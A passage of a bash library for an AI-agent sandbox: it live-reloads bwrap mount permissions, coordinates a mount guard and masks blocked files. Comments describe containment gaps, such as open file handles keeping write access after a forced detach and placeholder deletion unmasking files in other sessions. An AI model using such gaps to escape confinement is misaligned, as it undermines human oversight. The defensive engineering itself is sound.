                    ro)   printf '  + read-only overlay   %s\n' "$_b" ;;
                    *)    printf '  + mask                %s\n' "$_b" ;;
                esac
                _RL_NACT=$((_RL_NACT + 1)) ;;
            REAPPLY) printf '  ~ re-create (hidden by a new bind above it)  %s\n' "$_b"; _RL_NACT=$((_RL_NACT + 1)) ;;
            NOTE)    printf '  = %s\n' "$_a" ;;
            REFUSE)  printf '  ! cannot add %s: %s\n' "$_a" "$_b"; _RL_NBAD=$((_RL_NBAD + 1)) ;;
            RESTART) printf '  ! needs restart: %s\n' "$_a"; _RL_NBAD=$((_RL_NBAD + 1)) ;;
            ERROR)   printf '  ! %s\n' "$_a"; _RL_NBAD=$((_RL_NBAD + 1)) ;;
        esac
    done < "$1"
    return 0
}

# ── Reload: apply ────────────────────────────────────────────────

_RL_HELPER=""; _RL_PID=""; _RL_NSINO=""; _RL_ERR=""
# _rl_helper KIND PATH [FTYPE UID OPTS] — run backends/mount-repair.py
# in the sandbox's namespaces. Status: the helper's (0 done, 1 refused,
# 2 not possible, 3 busy); _RL_ERR holds its message.
_rl_helper() {
    local _out _rc=0
    _out="$(timeout 15 python3 -I "$_RL_HELPER" "$_RL_PID" "$_RL_NSINO" "$@" 2>&1 >/dev/null </dev/null)" || _rc=$?
    _RL_ERR="${_out//$'\n'/; }"
    if [[ $_rc -eq 124 ]]; then _RL_ERR="the helper timed out"; _rc=2; fi
    [[ $_rc -eq 0 || -n "$_RL_ERR" ]] || _RL_ERR="helper failed (status $_rc)"
    return $_rc
}

# _rl_verify PATH WANT — the sandbox's own table agrees (ro | rw | any).
_rl_verify() {
    local _mp
    _mg_read_mountinfo "$_RL_PID" || return 1
    _mp="$(_mg_esc "$1")"
    [[ -n "${_MG_TOP_FS[$_mp]+x}" ]] || return 1
    case "$2" in
        ro) _mg_is_ro "${_MG_TOP_OPTS[$_mp]}" ;;
        rw) ! _mg_is_ro "${_MG_TOP_OPTS[$_mp]}" ;;
        *) return 0 ;;
    esac
}

_rl_say() { printf '    %s\n' "$*"; }

# _reload_apply PLAN TARGET_PID NS_INODE SESSDIR FORCE — apply REVOKE,
# ADD and REAPPLY lines to the running sandbox and update the mount
# state (_MG_* arrays; the caller writes them). Status 0 when every
# action took effect, 3 when some did not.
_reload_apply() {
    local _plan="$1" _sdir="$4" _force="$5" _act _a _b _c _d _e _f _rc _o _ft _uid _opts _i
    local _fail=0 _mp _detached=false _nodet
    local -A _present_opts=()
    _RL_HELPER="$SANDBOX_DIR/backends/mount-repair.py"; _RL_PID="$2"; _RL_NSINO="$3"
    _mg_load_state "$_sdir/state.tsv" || return 1
    _mg_read_mountinfo "$_RL_PID" || { echo "  cannot read the sandbox's mount table" >&2; return 1; }
    for _mp in "${!_MG_TOP_OPTS[@]}"; do _present_opts["$_mp"]="${_MG_TOP_OPTS[$_mp]}"; done
    exec 8< "$_plan"
    while IFS=$'\x1f' read -r -u 8 _act _a _b _c _d _e _f; do
        case "$_act" in
        REVOKE)
            _ft=""; _uid=""
            for _i in "${!_MG_PATH[@]}"; do
                if [[ "${_MG_PATH[_i]}" == "$_a" ]]; then _ft="${_MG_FTYPE[_i]}"; _uid="${_MG_UID[_i]}"; fi
            done
            if [[ -z "$_ft" && -e "$_a" ]]; then
                if [[ -d "$_a" ]]; then _ft=d; else _ft=f; fi
                _uid="$(stat -c %u -- "$_a" 2>/dev/null)" || _uid=""
            fi
            _detached=false
            _rc=0; _rl_helper revoke "$_a" || _rc=$?
            if [[ $_rc -eq 1 && "$_RL_ERR" == *"not a mount point"* && -n "$_ft" ]]; then
                _rc=0; _rl_helper ro "$_a" "$_ft" "$_uid" nosuid,nodev || _rc=$?
            fi
            _nodet=""
            if [[ $_rc -eq 3 && "$_force" == true ]]; then
                # A lazy unmount takes every mount below the path with it
                # (masks and read-only overlays inside it): not with those.
                for _i in "${!_MG_PATH[@]}"; do
                    if [[ "${_MG_PATH[_i]}" == "$_a"/* ]] && ! _reload_volatile "${_MG_PATH[_i]}"; then
                        echo "  ! $_a: --force-detach would also drop the protection mounted at ${_MG_PATH[_i]}; not detached" >&2
                        _nodet=1; break
                    fi
                done
            fi
            if [[ $_rc -eq 3 && "$_force" == true && -z "$_nodet" ]]; then
                _rc=0; _rl_helper detach "$_a" || _rc=$?
                if [[ $_rc -eq 0 ]]; then
                    _detached=true
                    echo "  ! $_a: detached although files are open for writing. Handles that are already open KEEP write access; only the path stops showing the mount."
                    _rc=0; _rl_helper ro "$_a" "$_ft" "$_uid" nosuid,nodev || _rc=$?
                    if [[ $_rc -ne 0 ]]; then
                        _rl_say "(could not place a read-only overlay afterwards: $_RL_ERR)"
                        _rc=0
                    fi
                fi
            fi
            if [[ $_rc -eq 0 ]]; then
                if [[ "$_detached" == true ]] || _rl_verify "$_a" ro; then
                    echo "  revoked  $_a"
                    _rl_state_set ro "$_a" 1 "${_ft:+ro}" "$_ft" "$_uid" rev
                else
                    echo "  ! $_a: revoke reported success but the sandbox's mount table disagrees" >&2
                    _fail=1
                fi
            elif [[ $_rc -eq 3 ]]; then
                echo "  ! BUSY   $_a: files are open for writing, so it stays WRITABLE. Close them and reload again, or use --force-detach (open handles then keep their access)."
                _fail=1
            else
                echo "  ! $_a: could not revoke: $_RL_ERR" >&2
                _fail=1
            fi ;;
        ADD|REAPPLY)
            _o="${_present_opts[$(_mg_esc "$_b")]:-nosuid,nodev}"
            if [[ -z "$_d" ]]; then
                echo "  ! $_b: cannot be mounted live (not a bind or mask of the kind the helper can create); restart the session" >&2
                _fail=1; continue
            fi
            _rc=0
            case "$_d" in
                rw|ro) _rl_helper "$_d" "$_b" "$_e" "$_f" "$_o" || _rc=$? ;;
                *)     _rl_helper "$_d" "$_b" || _rc=$? ;;
            esac
            if [[ $_rc -eq 0 ]]; then
                case "$_d" in rw) _opts=rw ;; ro) _opts=ro ;; *) _opts=any ;; esac
                if _rl_verify "$_b" "$_opts"; then
                    if [[ "$_act" == ADD ]]; then
                        echo "  mounted  $_b ($_a)"
                        _rl_state_set "$_a" "$_b" "$_c" "$_d" "$_e" "$_f" reload
                    else
                        echo "  restored $_b"
                    fi
                else
                    echo "  ! $_b: mounted, but the sandbox's mount table does not show it as expected" >&2
                    _fail=1
                fi
            else
                if [[ "$_act" == ADD ]]; then
                    case "$_RL_ERR" in
                        *"does not exist"*|*"not the host's object"*|*"symlink"*)
                            echo "  ! $_b: not visible in the sandbox as the host's own path ($_RL_ERR). Only paths the sandbox can already see can be added live; restart the session." >&2 ;;
                        *) echo "  ! $_b: $_RL_ERR" >&2 ;;
                    esac
                else
                    echo "  ! $_b: could not be re-created after the new bind above it: $_RL_ERR. It is now served by that bind." >&2
                fi
                _fail=1
            fi ;;
        esac
    done
    exec 8<&-
    [[ $_fail -eq 0 ]] || return 3
    return 0
}

# ── Reload: command ──────────────────────────────────────────────

_sess_reload_usage() {
    cat <<'EOF'
Usage: agent-sandbox reload [ID | --project DIR] [--dry-run] [--force-detach]

Apply the mount-level part of a config change to a RUNNING sandbox
session (bwrap only), without restarting it. The configuration (user
config, conf.d, admin pins, denied paths) is loaded and validated exactly
as at launch, the mounts it asks for are compared with the session's, and
the difference is applied from the host:

  * a path that became writable is bound writable (it must already be
    visible in the sandbox); overlays inside it are put on top;
  * a path that is no longer writable is remounted READ-ONLY. If files
    are open for writing the kernel refuses (EBUSY): it is reported and
    stays writable. --force-detach detaches it instead; processes that
    already hold files open keep their write access, only the path stops
    showing the mount;
  * environment (SANDBOX_ENV, PATH, ...) and everything else a running
    process cannot pick up is listed as "needs restart" and not applied.

With no argument the session of the current directory's project is used;
it is an error if that is ambiguous. --dry-run prints the plan and
changes nothing.

Exit status: 0 applied (or nothing to do); 1 error, nothing applied;
2 usage; 3 applied partly: some changes were refused, busy or need a
restart.
EOF
}

# _sess_find_ns_pid LAUNCHER SESSDIR — "<pid> <mnt-ns-inode>" of the
# sandbox's init (from the guard's handshake file, else by searching the
# launcher's descendants for the expected mounts; needs _MG_ESC loaded).
_sess_find_ns_pid() {
    local _l="$1" _sd="$2" _np="" _ni="" _nst="" _t
    if [[ -f "$_sd/ns" && ! -L "$_sd/ns" ]]; then
        read -r _np _ni _nst < "$_sd/ns" 2>/dev/null || true
        if [[ "$_np" =~ ^[0-9]+$ && "$_ni" =~ ^[0-9]+$ && "$_nst" =~ ^[0-9]+$ ]] \
           && [[ "$(_proc_starttime "$_np" 2>/dev/null)" == "$_nst" ]] \
           && [[ "$(stat -L -c %i "/proc/$_np/ns/mnt" 2>/dev/null)" == "$_ni" ]]; then
            printf '%s %s' "$_np" "$_ni"; return 0
        fi
    fi
    _t="$(_mount_guard_find_target "$_l")" || return 1
    _np="${_t%% *}"
    _ni="$(stat -L -c %i "/proc/$_np/ns/mnt" 2>/dev/null)" || return 1
    [[ "$_ni" =~ ^[0-9]+$ ]] || return 1
    printf '%s %s' "$_np" "$_ni"
}

_sess_reload_run() {
    local _sd="$1" _dry="$2" _force="$3" _pd _tgt _tpid _nsino _rc=0 _gen _i _ack
    local _id _proj _lpid _chd _conf _hae _interval
    _sess_read "$_sd" || { echo "agent-sandbox: the session record is unreadable" >&2; return 1; }
    _id="${_SESS[id]}"; _proj="${_SESS[project]}"; _lpid="${_SESS[launcher_pid]}"
    _chd="${_SESS[chaperon_dir]:-}"; _conf="${_SESS[conf]:-}"; _hae="${_SESS[home_access_env]:-}"
    local _cpid="${_SESS[chaperon_pid]:-}" _cstart="${_SESS[chaperon_start]:-}"
    _rc=0; _sess_alive || _rc=$?
    if [[ $_rc -ne 0 ]]; then
        echo "agent-sandbox: session $_id is no longer running" >&2; return 1
    fi
    if [[ ! -r "$_sd/state.tsv" ]]; then
        echo "agent-sandbox: session $_id has no mount state (started by a version without live reload); restart it" >&2
        return 1
    fi
    _mg_load_state "$_sd/state.tsv" || { echo "agent-sandbox: session $_id has an unreadable mount state" >&2; return 1; }
    if [[ -n "$_conf" && ! ( -f "$_conf" && -O "$_conf" ) ]]; then
        # It is sourced as you: only a file you own (records are host-only,
        # see _sess_register; a config the project holds is as trusted as
        # at launch, and a restart would load it the same way).
        echo "agent-sandbox: the session was started with SANDBOX_CONF=$_conf, which is not a file owned by you; refusing to load it. Restart the session, or reload from a shell with the right SANDBOX_CONF set" >&2
        return 1
    fi
    _tgt="$(_sess_find_ns_pid "$_lpid" "$_sd")" || {
        echo "agent-sandbox: cannot find the sandbox's mount namespace (still starting?)" >&2; return 1; }
    _tpid="${_tgt%% *}"; _nsino="${_tgt#* }"

    _pd="$(mktemp -d "${TMPDIR:-/tmp}/agent-sandbox-reload-XXXXXX")" || return 1
    local -a _penv=()
    # env wants its -u options before the NAME=VALUE words.
    if [[ -z "$_conf" ]]; then _penv+=(-u SANDBOX_CONF); fi
    if [[ -z "$_hae" ]]; then _penv+=(-u HOME_ACCESS); fi
    # Sourcing this library reset the exported launch overrides (env wins
    # over config at launch) to the defaults; hand the planning child the
    # values the reloader's environment actually had, as a launch would.
    local _ov _ovv
    for _ov in PRIVATE_TMP PRIVATE_IPC FILTER_PASSWD NETWORK_FILTER_MODE NETWORK_FILTER_FALLBACK \
               NETWORK_MAIL_BLOCK MOUNT_GUARD MOUNT_GUARD_INTERVAL MOUNT_GUARD_REBIND; do
        _ovv="_${_ov}_OVERRIDE"; _ovv="${!_ovv:-}"
        if [[ -n "$_ovv" ]]; then _penv+=("$_ov=$_ovv"); else _penv=(-u "$_ov" "${_penv[@]}"); fi
    done
    if [[ -n "$_conf" ]]; then _penv+=("SANDBOX_CONF=$_conf"); fi
    if [[ -n "$_hae" ]]; then _penv+=("HOME_ACCESS=$_hae"); fi
    local -a _pargs=(--backend bwrap --project-dir "$_proj" --plan-out "$_pd")
    if [[ -n "$_chd" ]]; then _pargs+=(--plan-chaperon-dir "$_chd"); fi
    echo "Session $_id: $_proj"
    _rc=0
    env "${_penv[@]}" "$SANDBOX_DIR/sandbox-exec.sh" "${_pargs[@]}" -- true >"$_pd/out" 2>"$_pd/err" </dev/null || _rc=$?
    if [[ -s "$_pd/err" ]]; then
        # Informational notes (one per blocklist entry the network layer
        # cannot enforce, ...) would bury the plan: count them unless the
        # configuration could not be loaded.
        local _nn
        _nn="$(grep -c '^sandbox: NOTE' "$_pd/err")"
        if [[ $_rc -ne 0 || ! -r "$_pd/state.tsv" ]]; then
            echo "Config messages:"
            sed 's/^/  /' "$_pd/err"
        elif grep -qv '^sandbox: NOTE' "$_pd/err"; then
            echo "Config messages:"
            grep -v '^sandbox: NOTE' "$_pd/err" | sed 's/^/  /'
            if (( _nn > 0 )); then echo "  (and $_nn informational notes)"; fi
        elif (( _nn > 0 )); then
            echo "Config messages: $_nn informational notes"
        fi
    fi
    if [[ $_rc -ne 0 || ! -r "$_pd/state.tsv" ]]; then
        echo "agent-sandbox: the configuration could not be loaded or validated (status $_rc); session unchanged" >&2
        rm -rf -- "$_pd"; return 1
    fi

    _mg_read_mountinfo "$_tpid" || { echo "agent-sandbox: cannot read the sandbox's mount table" >&2; rm -rf -- "$_pd"; return 1; }
    _RL_PROTECT="$(_sess_base_dir 2>/dev/null)" || _RL_PROTECT=""
    _reload_plan "$_sd/state.tsv" "$_pd/state.tsv" > "$_pd/plan" || { cat "$_pd/plan" >&2; rm -rf -- "$_pd"; return 1; }
    _reload_env_diff "$_sd/launch-config" "$_pd/launch-config" >> "$_pd/plan"
    if [[ ! -s "$_pd/plan" ]]; then
        echo "Nothing to do: the session already matches the configuration."
        rm -rf -- "$_pd"; return 0
    fi
    if [[ "$_dry" == true ]]; then echo "Plan (dry run, nothing applied):"; else echo "Plan:"; fi
    _reload_print_plan "$_pd/plan"
    if [[ "$_dry" == true ]]; then rm -rf -- "$_pd"; return 0; fi

    local _arc=0
    if [[ $_RL_NACT -gt 0 ]]; then
        echo "Applying:"
        # While the mounts change under the guard's old expectations it
        # must not "repair" a revoke back to writable: it pauses its checks
        # until this marker (reloader pid + start time) is gone or stale.
        printf '%s %s\n' "$$" "$(_proc_starttime "$$")" > "$_sd/reloading" 2>/dev/null || true
        _reload_apply "$_pd/plan" "$_tpid" "$_nsino" "$_sd" "$_force" || _arc=$?
        if [[ $_arc -eq 1 ]]; then rm -f -- "$_sd/reloading"; rm -rf -- "$_pd"; return 1; fi
        # _reload_apply left the new state in the _MG_* arrays.
        _mg_dump_state "$_sd/state.tsv" || { rm -f -- "$_sd/reloading"; echo "agent-sandbox: cannot write the new mount state" >&2; rm -rf -- "$_pd"; return 1; }
    fi
    local _lvl="info" _k _v
    if [[ -r "$_pd/chaperon-view" ]]; then
        while IFS=$'\t' read -r _k _v; do
            if [[ "$_k" == log_level ]]; then _lvl="$_v"; fi
        done < "$_pd/chaperon-view"
    fi
    _sess_write_view "$_sd/state.tsv" "$_sd/chaperon-view" "$_lvl" || true
    _gen="$(date +%s%N)"
    printf '%s\n' "$_gen" > "$_sd/.state.gen.$$" && mv -f -- "$_sd/.state.gen.$$" "$_sd/state.gen"

    # Tell the guard and the chaperon to re-read their host-only files.
    local _gp="" _gs="" _sent=0
    if [[ -f "$_sd/guard.pid" && ! -L "$_sd/guard.pid" ]]; then
        read -r _gp _gs < "$_sd/guard.pid" 2>/dev/null || true
        if _sess_signal_verified "$_gp" "$_gs" "$_lpid" USR1; then _sent=1; fi
    fi
    if [[ $_sent -eq 1 ]]; then
        _interval="${MOUNT_GUARD_INTERVAL:-5}"
        [[ "$_interval" =~ ^[0-9]+$ ]] || _interval=5
        _ack=""
        for _i in $(seq 1 $(( (_interval + 6) * 5 ))); do
            _ack="$(cat "$_sd/guard.ack" 2>/dev/null)" || _ack=""
            [[ "$_ack" == "$_gen" ]] && break
            sleep 0.2
        done
        if [[ "$_ack" == "$_gen" ]]; then echo "Mount guard: now guarding the new set."
        else echo "! Mount guard: did not confirm in time; it re-reads the new set on its own signal handling." >&2; _arc=3; fi
    else
        echo "Mount guard: not running for this session (MOUNT_GUARD=off?); the new set is not watched."
    fi
    rm -f -- "$_sd/reloading"
    if _sess_signal_verified "$_cpid" "$_cstart" "$_lpid" USR1; then
        echo "Chaperon: told to re-read its view."
    else
        echo "Chaperon: not running for this session; nothing to tell."
    fi
    rm -rf -- "$_pd"
    if [[ $_arc -ne 0 || $_RL_NBAD -gt 0 ]]; then
        echo "Done, with items that were not applied (see above)."
        return 3
    fi
    echo "Done."
    return 0
}

_sess_cli_reload() {
    local _id="" _proj="" _dry=false _force=false _base _rc=0 _sd _backend _ver
    while (( $# > 0 )); do
        case "$1" in
            -h|--help) _sess_reload_usage; return 0 ;;
            --dry-run) _dry=true ;;
            --force-detach) _force=true ;;
            --project)
                if (( $# < 2 )); then echo "Error: --project needs a directory" >&2; return 2; fi
                _proj="$2"; shift ;;
            --project=*) _proj="${1#--project=}" ;;
            -*) echo "Error: unknown option '$1' (agent-sandbox reload --help)" >&2; return 2 ;;
            *)
                if [[ -n "$_id" ]]; then echo "Error: only one session id can be given" >&2; return 2; fi
                _id="$1" ;;
        esac
        shift
    done
    if [[ -n "$_id" && -n "$_proj" ]]; then
        echo "Error: give a session id or --project, not both" >&2; return 2
    fi
    _base="$(_sess_base_dir)"
    _sess_resolve "$_base" "$_id" "$_proj" || return $?
    _sd="${_SESS[dir]}"; _backend="${_SESS[backend]}"; _ver="${_SESS[version]}"
    if [[ "$_backend" != bwrap ]]; then
        echo "agent-sandbox: live reload is not supported on the $_backend backend (it needs bwrap); restart session ${_SESS[id]} to apply config changes" >&2
        return 1
    fi
    if [[ "$_ver" != "$(_sess_version)" ]]; then
        echo "agent-sandbox: session ${_SESS[id]} runs $_ver but $(_sess_version) is installed; the mount sets may not be comparable. Restart it." >&2
        return 1
    fi
    if ! command -v python3 >/dev/null 2>&1 || [[ ! -f "$SANDBOX_DIR/backends/mount-repair.py" ]]; then
        echo "agent-sandbox: live reload needs python3 and backends/mount-repair.py" >&2
        return 1
    fi
    if command -v flock >/dev/null 2>&1; then
        (
            flock -n 9 || { echo "agent-sandbox: another reload of session ${_SESS[id]} is in progress" >&2; exit 1; }
            _sess_reload_run "$_sd" "$_dry" "$_force"
        ) 9>"$_sd/lock" || _rc=$?
    else
        _sess_reload_run "$_sd" "$_dry" "$_force" || _rc=$?
    fi
    return $_rc
}

# _sess_cli sessions|reload ARGS... — the `agent-sandbox` subcommands.
# Host-side only: refuses nothing inside a sandbox by itself, but a
# sandbox sees no registry (see the header of this section).
_sess_cli() {
    local _cmd="$1" _rc=0
    shift
    set +e
    case "$_cmd" in
        sessions) _sess_cli_sessions "$@" || _rc=$? ;;
        reload)   _sess_cli_reload "$@" || _rc=$? ;;
        *)        echo "Error: unknown subcommand '$_cmd'" >&2; _rc=2 ;;
    esac
    return $_rc
}

# ── Test-harness early-return ────────────────────────────────────
#
# Tests can source this file as a function library by setting
# _SANDBOX_LIB_NO_INIT=1 before sourcing. Phases 1–3 (admin source,
# user source, enforcement) and downstream validation/backend
# detection are skipped, but every helper function and the admin/user
# snapshot machinery above is defined and ready to call.
#
# Production callers (sandbox-exec.sh, sbatch-sandbox.sh,
# srun-sandbox.sh) leave _SANDBOX_LIB_NO_INIT unset and get the full
# init. The variable is internal — neither config nor environment
# should set it; only the in-tree unit-test harness does.
[[ "${_SANDBOX_LIB_NO_INIT:-}" == "1" ]] && return 0

_load_config_layers

# ── Validate config ──────────────────────────────────────────────

# Tracking arrays populated by `_ensure_blocked_files_exist`: paths we
# created on host so the sandbox could --ro-bind /dev/null over them.
# `_cleanup_materialized_blocked_files` (sandbox-exec.sh trap) reads
# these to remove placeholders post-exit when `--cleanup-materialized`
# was passed. Both arrays are launch-scoped — cleared on each invocation.
_MATERIALIZED_FILES=()
_MATERIALIZED_DIRS=()

# Materialize each BLOCKED_FILES entry as an empty placeholder if it
# doesn't exist on host. Closes the gap (#73) where the previous
# launch-time `[[ -e $blocked ]]` guard in backends/bwrap.sh and
# backends/firejail.sh silently skipped missing entries — leaving them
# unenforced — AND avoids bwrap's own ensure_file → creat() side effect
# (which creates a host stub during mount-setup with no visibility or
# permission control by the sandbox).
#
# Why materialize rather than fail outright? The default agent configs
# (agents/*/config.conf) seed BLOCKED_FILES with canonical paths like
# $HOME/.claude/CLAUDE.md that may legitimately not exist on a fresh
# install. Pure refuse-to-start would break the out-of-the-box launch
# for every fresh user. Materializing a zero-byte placeholder where the
# user has write access preserves UX and gives the bind a clean target.
# Where the user CAN'T materialize the path (non-writable parent,
# read-only mount, parent doesn't exist and can't be created), we fail
# loud with a list of every un-materializable entry so the user knows
# exactly what to fix.
#
# Loudness: every materialized path triggers a `WARNING:` line on stderr
# so the user knows exactly what host-side state we touched. With opt-in
# `--cleanup-materialized` (or `CLEANUP_MATERIALIZED_BLOCKED_FILES=1`),
# the EXIT trap in sandbox-exec.sh removes these placeholders post-exit
# IFF they're still empty (file size 0; directory empty). A
# user/agent write between launch and exit retains the file with a
# `kept` note on stderr.
#
# Skipped under Landlock: BLOCKED_FILES has no effect there (additive-
# rules model — no per-file hiding), so the existing config-load
# warning ("BLOCKED_FILES has no effect with the Landlock backend") is
# the only signal. Creating placeholders in places the user marked for
# blocking, when blocking won't happen, would be gratuitous host
# pollution.
_ensure_blocked_files_exist() {
    _MATERIALIZED_FILES=()
    _MATERIALIZED_DIRS=()

    [[ "${SANDBOX_BACKEND:-auto}" == "landlock" ]] && return 0
    [[ ${#BLOCKED_FILES[@]} -gt 0 ]] || return 0

    local _missing=()
    local _entry _parent _dir _dirs_created _ancestor
    for _entry in "${BLOCKED_FILES[@]}"; do
        [[ -e "$_entry" || -L "$_entry" ]] && continue
        _parent="$(dirname "$_entry")"
        # Walk up the missing ancestors so we can record exactly which
        # directories we created (for symmetric cleanup later). Order:
        # shallowest-missing first, so deepest is last → cleanup-reverse
        # removes leaf-first.
        _dirs_created=()
        if [[ ! -d "$_parent" ]]; then
            _ancestor="$_parent"
            while [[ -n "$_ancestor" && "$_ancestor" != "/" && ! -d "$_ancestor" ]]; do
                _dirs_created=("$_ancestor" "${_dirs_created[@]}")
                _ancestor="$(dirname "$_ancestor")"
            done
            mkdir -p "$_parent" 2>/dev/null || true
        fi
        if ! touch "$_entry" 2>/dev/null; then
            _missing+=("$_entry")
            continue
        fi
        # Successful materialization: track + warn.
        _MATERIALIZED_FILES+=("$_entry")
        if [[ ${#_dirs_created[@]} -gt 0 ]]; then
            _MATERIALIZED_DIRS+=("${_dirs_created[@]}")
        fi
        echo "WARNING: agent_sandbox materialized empty placeholder at '$_entry' for BLOCKED_FILES masking. To prevent this, ensure the file exists before launch, or remove it from BLOCKED_FILES." >&2
        if [[ ${#_dirs_created[@]} -gt 0 ]]; then
            local _d
            for _d in "${_dirs_created[@]}"; do
                echo "WARNING:   also created parent directory '$_d' (will be removed by --cleanup-materialized only if still empty)." >&2
            done
        fi
    done

    if [[ ${#_missing[@]} -gt 0 ]]; then
        echo "Error: BLOCKED_FILES entries do not exist and cannot be created on host:" >&2
        local _m
        for _m in "${_missing[@]}"; do
            echo "  $_m" >&2
        done
        echo "" >&2
        echo "Each entry must either exist on host (e.g., 'touch \"$_m\"')" >&2
        echo "or be removed from BLOCKED_FILES. See docs/configure.md §BLOCKED_FILES." >&2
        exit 1
    fi
}

# Launcher-vs-exec dispatcher used by backend_exec sites.
#
# Normal path: the launcher exec's into bwrap/firejail. Once exec
# happens, the launcher process is gone and no post-exit hook can fire.
# That's fine for steady-state, but it makes --cleanup-materialized
# impossible: there's no surviving process to run cleanup when the
# sandbox exits.
#
# When _CLEANUP_MATERIALIZED=1 (or some other future post-exit hook is
# armed), we instead run the sandbox as a foreground CHILD of the
# launcher, wait, and return its exit code so the launcher's existing
# EXIT trap can fire cleanup. SIGTERM / SIGINT are forwarded to the
# child so signal-driven termination stays well-defined.
_SANDBOX_CHILD_PID=""
_sandbox_forward_signal() {
    [[ -n "${_SANDBOX_CHILD_PID:-}" ]] || return 0
    kill -"$1" "$_SANDBOX_CHILD_PID" 2>/dev/null || true
}

_exec_or_run_sandbox() {
    if [[ "${_CLEANUP_MATERIALIZED:-0}" != "1" ]]; then
        exec "$@"
    fi
    # `<&0` is load-bearing: without job control bash points a
    # background command's stdin at /dev/null, which would leave an
    # interactive agent with no input in --cleanup-materialized mode.
    "$@" <&0 &
    _SANDBOX_CHILD_PID=$!
    trap '_sandbox_forward_signal TERM' TERM
    trap '_sandbox_forward_signal INT'  INT
    trap '_sandbox_forward_signal HUP'  HUP
    wait "$_SANDBOX_CHILD_PID" 2>/dev/null
    local _rc=$?
    trap - TERM INT HUP
    _SANDBOX_CHILD_PID=""
    return "$_rc"
}

# ── Live-launch registry (guards --cleanup-materialized) ─────────
#
# A BLOCKED_FILES placeholder materialized by launch A may be the
# /dev/null mount target of launch B running concurrently on the same
# host. Unlinking a file that is a mount point in another mount
# namespace succeeds on Linux >= 3.18 and DETACHES that mount in every
# namespace, so A's post-exit cleanup would silently unmask the file in
# B (and B's agent could then create it with its own content on the
# host). Every launch therefore registers itself (pid + start time) in
# a per-user, per-host registry before materializing anything, and the
# cleanup keeps all placeholders while any other registered launch is
# still alive. Registration and the cleanup's check-then-delete take
# the same flock, so a launch that registers after the check simply
# re-materializes what was removed.
_live_registry_dir() {
    local _base="${XDG_RUNTIME_DIR:-}"
    if [[ -z "$_base" || ! -d "$_base" || ! -O "$_base" ]]; then
        _base="${TMPDIR:-/tmp}"
    fi
    printf '%s/agent-sandbox-live-%s' "${_base%/}" "$(id -u)"
}


# Open + lock the registry dir; sets _LIVE_REG_DIR and _LIVE_REG_LOCKFD.
# Best effort: returns 1 (caller proceeds unguarded) if the dir cannot
# be created safely.
_live_registry_lock() {
    _LIVE_REG_DIR="$(_live_registry_dir)"
    _LIVE_REG_LOCKFD=""
    mkdir -m 700 -- "$_LIVE_REG_DIR" 2>/dev/null || true
    if [[ -L "$_LIVE_REG_DIR" || ! -d "$_LIVE_REG_DIR" || ! -O "$_LIVE_REG_DIR" ]]; then
        return 1
    fi
    if command -v flock >/dev/null 2>&1; then
        exec {_LIVE_REG_LOCKFD}>>"$_LIVE_REG_DIR/.lock" || { _LIVE_REG_LOCKFD=""; return 0; }
        flock -x "$_LIVE_REG_LOCKFD" 2>/dev/null || true
    fi
    return 0
}

_live_registry_unlock() {
    if [[ -n "${_LIVE_REG_LOCKFD:-}" ]]; then
        exec {_LIVE_REG_LOCKFD}>&-
        _LIVE_REG_LOCKFD=""
    fi
}

# Register this launcher ($$ survives the exec into the backend, so it
# stays alive exactly as long as the sandbox does).
_register_live_launch() {
    _live_registry_lock || return 0
    local _st
    _st="$(_proc_starttime $$)" || _st=""
    printf '%s\n' "$_st" > "$_LIVE_REG_DIR/$$" 2>/dev/null || true
    # Opportunistic prune: exec'd launches never deregister themselves.
    _other_live_launches >/dev/null
    _live_registry_unlock
}

# Print the PIDs of OTHER live registered launches; prune dead entries.
# Caller must hold the registry lock.
_other_live_launches() {
    local _f _pid _want _have
    for _f in "$_LIVE_REG_DIR"/*; do
        [[ -f "$_f" ]] || continue
        _pid="${_f##*/}"
        [[ "$_pid" =~ ^[0-9]+$ ]] || continue
        [[ "$_pid" == "$$" ]] && continue
        _want="$(cat "$_f" 2>/dev/null)" || _want=""
        _have="$(_proc_starttime "$_pid")" || _have=""
        if [[ -n "$_have" && "$_have" == "$_want" ]]; then
            printf '%s\n' "$_pid"
        else
            rm -f -- "$_f" 2>/dev/null || true
        fi
    done
}

# Remove placeholders + parent dirs created during the just-finished
# launch. Called by the EXIT trap in sandbox-exec.sh when the user
# opted into --cleanup-materialized (or CLEANUP_MATERIALIZED_BLOCKED_FILES=1).
#
# Conservative on purpose:
#   - Files: removed iff still 0 bytes. Anything that grew is retained
#     (the user or an agent wrote real content between launch and exit).
#   - Dirs:  removed iff still empty. `rmdir` fails closed; if the
#     directory accumulated state, it stays. Iterated leaf-first so a
#     created chain like /a/b/c collapses fully when nothing else lives
#     inside.
# Both retentions are reported on stderr with a 'kept' note so the user
# can see why.
_cleanup_materialized_blocked_files() {
    local _have_lock=false
    if _live_registry_lock; then
        _have_lock=true
        rm -f -- "$_LIVE_REG_DIR/$$" 2>/dev/null || true
    fi
    if [[ ${#_MATERIALIZED_FILES[@]} -eq 0 && ${#_MATERIALIZED_DIRS[@]} -eq 0 ]]; then
        $_have_lock && _live_registry_unlock
        return 0
    fi

    # Other sandboxes on this host may have these placeholders mounted
    # over (see the live-launch registry above): keep everything.
    if $_have_lock; then
        local _others
        _others="$(_other_live_launches | tr '\n' ' ')"
        if [[ -n "${_others// /}" ]]; then
            echo "WARNING: kept ${#_MATERIALIZED_FILES[@]} materialized BLOCKED_FILES placeholder(s): other agent-sandbox sessions are running on this host (pids: ${_others% }) and may have them mounted. Deleting them would unmask the files inside those sessions." >&2
            _live_registry_unlock
            return 0
        fi
    fi

    local _f _d _size _i _netfs_kept=0
    for _f in "${_MATERIALIZED_FILES[@]}"; do
        if [[ ! -e "$_f" ]]; then
            continue
        fi
        # The registry only sees launches on THIS host. On a network
        # filesystem a sandbox on another client (e.g. a sandbox-wrapped
        # Slurm job on a compute node) may have this placeholder mounted
        # over, and unlinking it here makes that client drop the mount
        # (its dentry fails revalidation). Liveness on other hosts is
        # unknowable, so keep network-filesystem placeholders.
        if _path_on_network_fs "$_f"; then
            _netfs_kept=$((_netfs_kept + 1))
            continue
        fi
        _size=$(stat -c %s "$_f" 2>/dev/null || echo unknown)
        if [[ "$_size" == "0" ]]; then
            rm -f "$_f" 2>/dev/null || \
                echo "WARNING: kept '$_f': could not remove ($_size bytes, rm failed)." >&2
        else
            echo "WARNING: kept '$_f': no longer empty ($_size bytes)." >&2
        fi
    done

    # Iterate dirs deepest-first (we appended shallowest→deepest above,
    # so a reverse walk gives leaf-first removal).
    if [[ ${#_MATERIALIZED_DIRS[@]} -gt 0 ]]; then
